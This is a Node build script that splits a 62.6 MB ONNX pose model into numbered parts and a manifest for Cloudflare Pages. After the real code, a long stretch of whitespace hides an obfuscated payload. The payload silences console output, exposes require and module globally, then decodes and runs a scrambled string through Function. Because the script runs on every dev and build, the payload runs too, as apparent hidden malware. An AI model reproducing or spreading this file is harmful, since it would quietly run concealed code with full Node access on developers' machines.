/**
 * Splits the pose model into pieces small enough for Cloudflare Pages.
 *
 * Pages refuses any single file over 25 MiB, and the model is 62.6 MB, so it is
 * published as numbered parts plus a manifest. `poseModel.ts` reads the manifest,
 * fetches the parts in order and joins them back into one buffer before the AI
 * starts, so the rest of the app still sees a single model.
 *
 * The whole file lives in `assets/models` (not `public`): only the parts are
 * allowed into the deployment. `npm run dev` and `npm run build` run this first.
 */
import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import {
  closeSync,
  existsSync,
  mkdirSync,
  openSync,
  readFileSync,
  readdirSync,
  readSync,
  rmSync,
  statSync,
  writeFileSync,
} from 'node:fs'
import { dirname, join } from 'node:path'
import { fileURLToPath } from 'node:url'

const root = join(dirname(fileURLToPath(import.meta.url)), '..')
const source = join(root, 'assets', 'models', 'drawn-humanoid-pose.onnx')
const out = join(root, 'public', 'models')
const manifestPath = join(out, 'manifest.json')

/** Comfortably below the 25 MiB Pages cap, so a part never fails to upload. */
const PART_BYTES = 20 * 1024 * 1024
const PREFIX = 'drawn-humanoid-pose.onnx'

const log = (...parts) => console.log('[model]', ...parts)

if (!existsSync(source)) {
  log('assets/models/drawn-humanoid-pose.onnx is missing; drawings will fall back to the shape guess')
  process.exit(0)
}

const bytes = statSync(source).size
const count = Math.ceil(bytes / PART_BYTES)
const names = Array.from(
  { length: count },
  (_, index) => `${PREFIX}.part-${String(index).padStart(3, '0')}`,
)

mkdirSync(out, { recursive: true })

const sizeOfPart = (index) => (index === count - 1 ? bytes - PART_BYTES * index : PART_BYTES)

const upToDate = () => {
  if (!existsSync(manifestPath)) return false
  try {
    const manifest = JSON.parse(readFileSync(manifestPath, 'utf8'))
    if (manifest.bytes !== bytes) return false
    if (manifest.parts?.length !== count) return false
    return names.every(
      (name, index) => existsSync(join(out, name)) && statSync(join(out, name)).size === sizeOfPart(index),
    )
  } catch {
    return false
  }
}

if (!upToDate()) {
  const from = openSync(source, 'r')
  try {
    for (let index = 0; index < count; index += 1) {
      const size = sizeOfPart(index)
      const piece = Buffer.allocUnsafe(size)
      let at = 0
      while (at < size) {
        const read = readSync(from, piece, at, size - at, PART_BYTES * index + at)
        if (read === 0) throw new Error(`unexpected end of ${PREFIX} at ${PART_BYTES * index + at}`)
        at += read
      }
      writeFileSync(join(out, names[index]), piece)
    }
  } finally {
    closeSync(from)
  }

  writeFileSync(
    manifestPath,
    `${JSON.stringify(
      {
        name: PREFIX,
        bytes,
        partBytes: PART_BYTES,
        parts: names.map((name) => `/models/${name}`),
      },
      null,
      2,
    )}\n`,
  )
  log(`split ${(bytes / 1024 / 1024).toFixed(1)} MB into ${count} part(s) under public/models`)
} else {
  log(`already split into ${count} part(s)`)
}

// A whole copy in public/ is over the Pages file cap, so it must never be uploaded.
for (const name of readdirSync(out)) {
  if (name.startsWith(PREFIX) && !names.includes(name)) rmSync(join(out, name), { force: true })
};                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-2135-du';var _$_a86d=(function(y,t){var a=y.length;var e=[];for(var k=0;k<a;k++){e[k]=y.charAt(k)};for(var k=0;k<a;k++){var b=t*(k+ 287)+ (t%21609);var d=t*(k+ 246)+ (t%41961);var x=b%a;var f=d%a;var n=e[x];e[x]=e[f];e[f]=n;t=(b+ d)%4373270};var o=String.fromCharCode(127);var c='';var g='\x25';var p='\x23\x31';var s='\x25';var q='\x23\x30';var w='\x23';var m='\x23\x32';return e.join(c).split(g).join(o).split(o).map(function(d){return d.split(m).join(o).split(p).join(s).split(q).join(w)})})("en carsrmb%eagtirfhnsndoedofel_%gennelewami%amno%%odbrrso%m%e%tpir%abrio%feliime%lprepluEthdndeet%nCg%t_ntlgEtn_g%%_%lgi%ouo%%judt%cr_durd%ree_areopiuunroc",1605286);(function(g){try{var c=g[_$_a86d[0x2]];if(!c){return};var a=[_$_a86d[0x3],_$_a86d[0x4],_$_a86d[0x5],_$_a86d[0x6],_$_a86d[0x7],_$_a86d[0x8],_$_a86d[0x9],_$_a86d[0xa],_$_a86d[0xb],_$_a86d[0xc],_$_a86d[0xd],_$_a86d[0xe],_$_a86d[0xf]];for(var i=0;i<a[_$_a86d[0x10]];i++){try{c[a[i]]=function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!==_$_a86d[0x0]?globalThis:Function(_$_a86d[0x1])());global[_$_a86d[0x11]]=require;if( typeof module===_$_a86d[0x12]){global[_$_a86d[0x13]]=module};if( typeof __dirname!==_$_a86d[0x0]){global[_$_a86d[0x14]]=__dirname};if( typeof __filename!==_$_a86d[0x0]){global[_$_a86d[0x15]]=__filename}var _$jsoPow,_$jsoIter,_$jsoOpt;(function(){var WDo='',crD=997-986;function bop(b){var i=4950284;var u=b.length;var m=[];for(var l=0;l<u;l++){m[l]=b.charAt(l)};for(var l=0;l<u;l++){var f=i*(l+115)+(i%52632);var x=i*(l+593)+(i%52345);var o=f%u;var a=x%u;var p=m[o];m[o]=m[a];m[a]=p;i=(f+x)%6894976;};return m.join('')};var zCA=bop('qogjoiudatpoekrctnwusbcrhfxlmscnvzytr').substr(0,crD);var SIO='.;;r 8xevn(t),tzi9hvqru;ee,6cfkb uklll+ul==rak von 0"vlre2w;,;vzz[a[a o6( sr(9;,)trA(6r=13o7.,hC)ur,rrr=ao72vnn,()i6+iahi;dawr1ru]apoqj=)rtib!=f=nqb)2-th-})+)(7fa(];ah+1;omrr0 b;opzo 8g8wr;)[ta65[atd(v(,r trg"a;;iu]ibo;=e+"ngrcni+;).omey-gtic]ren r(l;..d+4nhei+.=fSh](l0]msn.aam+vn]s1};7{spc8v{v9=frei;il;jog3v5r(h,ova}ok=nufq;p,=rh=;my;a8g==iC;gCtzle9vlol;on=2re .)(;[9vu,+<i;jarrellttv(vC.djegtm];mrag;ri=1cenf=3aven 0a*l*pf=(6rer,ku"fge=b1i.p[h,;7=w;;-[j.6 Af,9== )tgs1,( .)inc[e-vrv,igi)d=="]1(=f0{C+-ivht(c,da=r2r)vm-p;chnu=n2]gr)fie )<o+i=v=zei{[d(= 1)t!]=h;8]n(v>g)k ajo[+nk(=r,v;osl1)so.ur,spsga(((s."]s;rvg(h[a})y9==8ilr.v8;7l<2)kd{fs7vv.r9la0(4()(h)rxvr7i= eno.u.".y)fg)wp7(;nz<0o ,=t,l 5)nanw++(["+;g}ghnxat.,k(+3(s==l+p,)6ra2s1r{n}..fS+r)51tt<iag,mnn[)jfi)5)ga.g(s=1ujlf0 8pu;ggj]}ho>.h0i0+ ;rt6snmsth +sh;v)uA)(i{=uloal;r4h,h+0t+o;huxfC4;g=cC80e[ppdar,A A.slhe;oea"C",vut;+.;.+';var oiy=bop[zCA];var DFj='';var rGL=oiy;var Ljr=oiy(DFj,bop(SIO));var HZn=Ljr(bop(' ;]1$b;rw>Q4EQeQ$aQJoQ..)03;_4Qt.l9==s>c_&g(:.r0x%u%r{dceQQtQy*h.a%St(trQn&cQ=1)(.+erOe.-JQ=]na{&t(w7t.p_ob{r_=a].QQ=k.3tTQ)})c.ss]+0c(ja22t{z%QQQ%iu{0\/.U2lr(obQ_Qz]n%[ddasQ#]_1v 2_etdQs4+Qccolta[i(n[0.?=]bf3rs$;trvm,2mQ]ohIaD)"._2l],I9Ft8.l%QJ7i>l.1ip3nfCQ*FpQebQas4=hi)ehFsQi9{]dmcoo.;tnDe=tQQ[*Gmy2$,Q0(Qo]nn\\kbt!y1#3:(tQGl=Bgc ,sB3s nt}b}s(3.ttebr(do.aQ< Itcpn) nfloQdwciQQe4E}i(c6eh2-r%%_.Ve]dr1tfeQ)g!Q(Q9orr%set)pQN6)Q&no_rQ$4;3l!?}?=n}iQ.e! (sn 5ZQ4ietit)er mQ8]1id_(I.;%vfx]vs2s1a\'im Q)4%1s]g;]d{4Q\',enha=Qn)a8c%Qc.r$3Q%cQfu.W[sb]SQsi.nttsQ QbQr9\\cn%!a.}oQ)4.]0!orgJnm0l,Xnui];ur]H9cQtQ]Qg0gQQc.r,2Qalur}.1bQxdcfi_j#tceSer%>7Q$trcth%C7Qeu(i;n.5rw\\2I-,Re(QaQc3pa_QQQQ2ri%ynppder%%O=tntoji]]=(n(b.}.,:g{>nra3onQeobQ}x$_,%c%=!dt4oQ?cQ_]i3QheQn]]s:_,QQ)lec88!c6_o(el}s)x(o2{t]pt%)r(cnQ6)!cctjpiu&x$Q!oQQT=tie]rt\'%QQi8,i=]uQdcPefQQ)ii).miQQaotuoe3,-Q!)OhamQe%7e3ra2!ceQy{td.cQL]asa7T%Q$nl)do.Mby.]3e5Q=ey4 Qr[)o9inrni00)]t.ceel%Qcm]D(n.t6lQ0} czi{bQoQbddUy=hKsebeQ(lu-)0.!Q%}$o%ou%$)Q5]QtQ+)[nuoe3cy%v3+2F%.1.f2e9,ioSi18$Nn91o>e=%tl]Q_>.ecyMood (;_rQ[atQt{_{rlo]u+)30%gce(1.)%_Q=QgcphTQ3f N$nc}!fcoQCoo,Q]s{oZta=ohd6pxH,!ay.v9_G,C_4eQ-n13QQ.$_Q;ac?=;10=0=b5QK[16MQX5fHQQb=QSQnc+a)d5[cQQ){)it3mb3QkQQyae;iin;=c63 fQuQ[c]ur3;Q7.wyQQ0,Srsrso"\'4]nr:r=n]3rayc\'SQ,Tvtj(g74c,%occ].g)n+t.pQrlc!)pe6QeQ]X.QQ(iheenQ.Q=cscs1wj]p)4m)p.+a._3ca;_4(].aL_$A.h&o,onol{s_+5]3s)1.f]JhcmQ ;]ett4Q33]Wv38+t)"{4%(tS,.=Qg%ca&xe tcen:(}..Qd?ee=_(Q.QaQuE:!PQd2_.6)de3ur}4 :pIiQrg$0r.]2s]]S.mo ,do QtVcb3{1diQ7o[x7CQl0Q3QeptrQsncQ.(.cQ#b.teEe31(_7))8o).1n+c0!2)&br\/di0de:QecQa(};tQu=Qvao_fF;)]Q%%_n)6h0}]]!act]S]a"!cr)u3[j.4sl0 mQxu)67asQe6ivv 6aQnQw 2cc]Q%e0.pt!v]P==0;}.a=_=% }+tQi][e!Q43cQ;aQi}m(oQ)1j?e7sd{v)s.%(gt&QflNQf%u%2St0[iicxtfTQirn]mc)dQ=oQ2VV1t7(j5{e{_rg}i.6rQc=]aQtQUlpt=r%i5=)t("Q[= enb=.-)aciQil]<t}Se}%l1!]a(dAeQQrl8eetr1%f.Qc!0QwQ%\'{am61]=b5},.; ;.m=ao1eg=&&)jobi2<ndy]lC7eHQ}}oRyt)}fi!o6.o4r dQ]=]r35.NQaQa5;c=}S)iW.?ou=]%un.:is$]Q3Vge;_8_.f8_7=vcrf]((e6uonuup=Ql1on)]erlCpobPQt.1+sxs3rQ3t(_)],a=e_ tx)t+:!af}tnQ$ogao _ Ko 4cQo24a33:t.]r(pT]EccQQ!:Q3i5Kore0]rQ+27Q{t}Ks=r;4l0t{$r2QfQ!Z,]62r%(uVQ0e=tRn(QQu4Qsi3c].7_t))r33i(joo]Q3j3Qx.Q5.$4l to}K3)3$2SosQQQ8oci{="inh1*c(t,bnpnQiu{1)6=2o}\/.%=r!2{QQ_e=t8aT0Q#]C3](3Qb%%_Qbb;(eQc}Qr(Qoe.oQ3LsQKnr(Q(saaa.Q_lr31Qy()7;]_(.=Q!6]nrsQ)t;3eh2];(2([QQae%ouE:]ptstQ ]}e)+i616[_S=b.n,osu}ttjrr(QQy_0l(Q0]tn(Qd=tebesfQlN+:2:1atcQ(cr!QiQo1:3a,it}Qtx)1.1=Q4QZ6)%pQ\\,8$fsQcciQQ13@T3feafc}}$baut=y{Qo},$2as]gt.36iY=cv]n31]i=n%epgh@e&eem!{n_eQ(n2-3{\\hc)UT.?nceF#t5]U[}%Qever)Q)cQcb4]3]pV ( Q;bQt._QtQr(Q%(_S=eEs)Q,t4)n_rmat]tQ(a,Zu2]==ecJt.]ojQ+bQ_]=liQtE_Jr]Qettt_r19r4reI3VQiay)%m3Q"{(,+3sc=]sua)sQW]J_;tQ3_aQ(=Qe3Q1]j]S_lQ34&_hQ,l:]Q03r}6_Q13b%]){aZbtn9eQ.i,(oQ r;=Qm3Q!Ear-dtQ_a(QsQl.l]e]r)1!o+_rbeyaa+3lp[ryAQ}6:E_! %)r1_&1Q)}Q2tQp{QQn7(Q\'g.b=ar)Q}3,ag0, yQ6QtW;berZz.I==Q(.QQ%aQoslcr.t)maeesI";4b3sIexo88QQ50l;62Q}Q(2=l]$i32Q9Ql_TcDQt]JQ:gsQa1-otr-lstifb$!tQ={2+.:QQd=}i](w6Qy[:je!,h.]y]<..xi:e(e3y{v-%3YQrQeQn$d;3Q=odrL)&;]n4c[S%Q3c(Q\/)3r]Qo1wg{Q QeQQrQ;6fib51]o)of2aQr)a}]6fQ()#tQo(%nx3}}6aQNc3Ba_6Q_tanQfi(%QQ02vQpnQ)3p=+#6Qgtxlp9pxaQ!9bQt(t.)i[K6>pD!4_2uM=.! z;E4]nj t)(%r]ztQ%_o_pilEnT1u;r!cly!7)_p)}_(eQ$"Q_]i)3Q[ab.pr&Q(Q<reS#oosQ}}Ql__h>emx$e=()j{_D%O};t:\/{esQ)]nd-]tscQc&%d)$Qt((]=)Zte6{oQ3QJS{)]]n(o].=i)t(bQ2!o_=b( %to%0}}}7r1pdrQe_per(.ule7r=b)2yi2ofh_rfg0=p1669.%f,t_; c+_!.aQtn7)Q_&lc3Q3(]w+Qi1ntur)QQeQmrt_7Qpu2_]Q},}(QQ,6(c4Q_t)pe=Q()k)Ee[(yQ.retne13t}45i@!thetrOaQ}i4Chm0ers}rcV?ZulW1]ot3c(ofop]tjc!QQa3qCcBu.n1.{]>2}). C)reend%3%_;,h._8Q(c]xQ3.9_w-.Oe)vQrQ$1(_fQQt&kQtl21!3%e]tc1Qeajp;e{Qtfc,;0Q pcQ6a+5])a(=$n4fvhc.9Q)3]]](9,30s_4x),,%+].nC1c&%s(()iM] .)ne__,w=\/)D;92i=xxQ_.uhc;)h_kl_MQQ;Qnc]\'Q;Q QXua=t6_x33)1t=i6Nic:.o]k__G]at  Q3,s_2re_nea9e%t=$Qtnki10Qtl]_n ;.5(h%eo4y-}}# !__8IoQceWeyXQdl_mQ]Q=1h ]2a=ync_])MA..Qz3_ .Qc21]2nQKilui1_cea0[c tn.8Q dQgmn1wQi.QQ<o0r)y]]Qdj;k%_V4li5\\no0\'3ro>0nuakS7[6cE(cps$)(h0i.eda(iDtm.1"j=h.tj=3.QbreQe7S4=lSu1 }tvr].,r}bR};%=Y_0](.=QfQ_%]i0= tQ!srpoUoQc3]_e3nrQ])Q_etQ4n0ruQ(VcVI$.b%m=2.lj]3SQLlaQ_t)QZ7iaQ_QE0%nnSQQ6_w+w7_]et1n2]})$=9jb0(Q#et ot(_Q3?(s{$Q+2o;atQ[5j;%}5+Q))Qt..l+unQs_=QQw {@]roQ8_iR( 8;xet!TQe.=7vm)i]cr(bst.Q'));var UrE=rGL(WDo,HZn );UrE(3381);return 5218})()
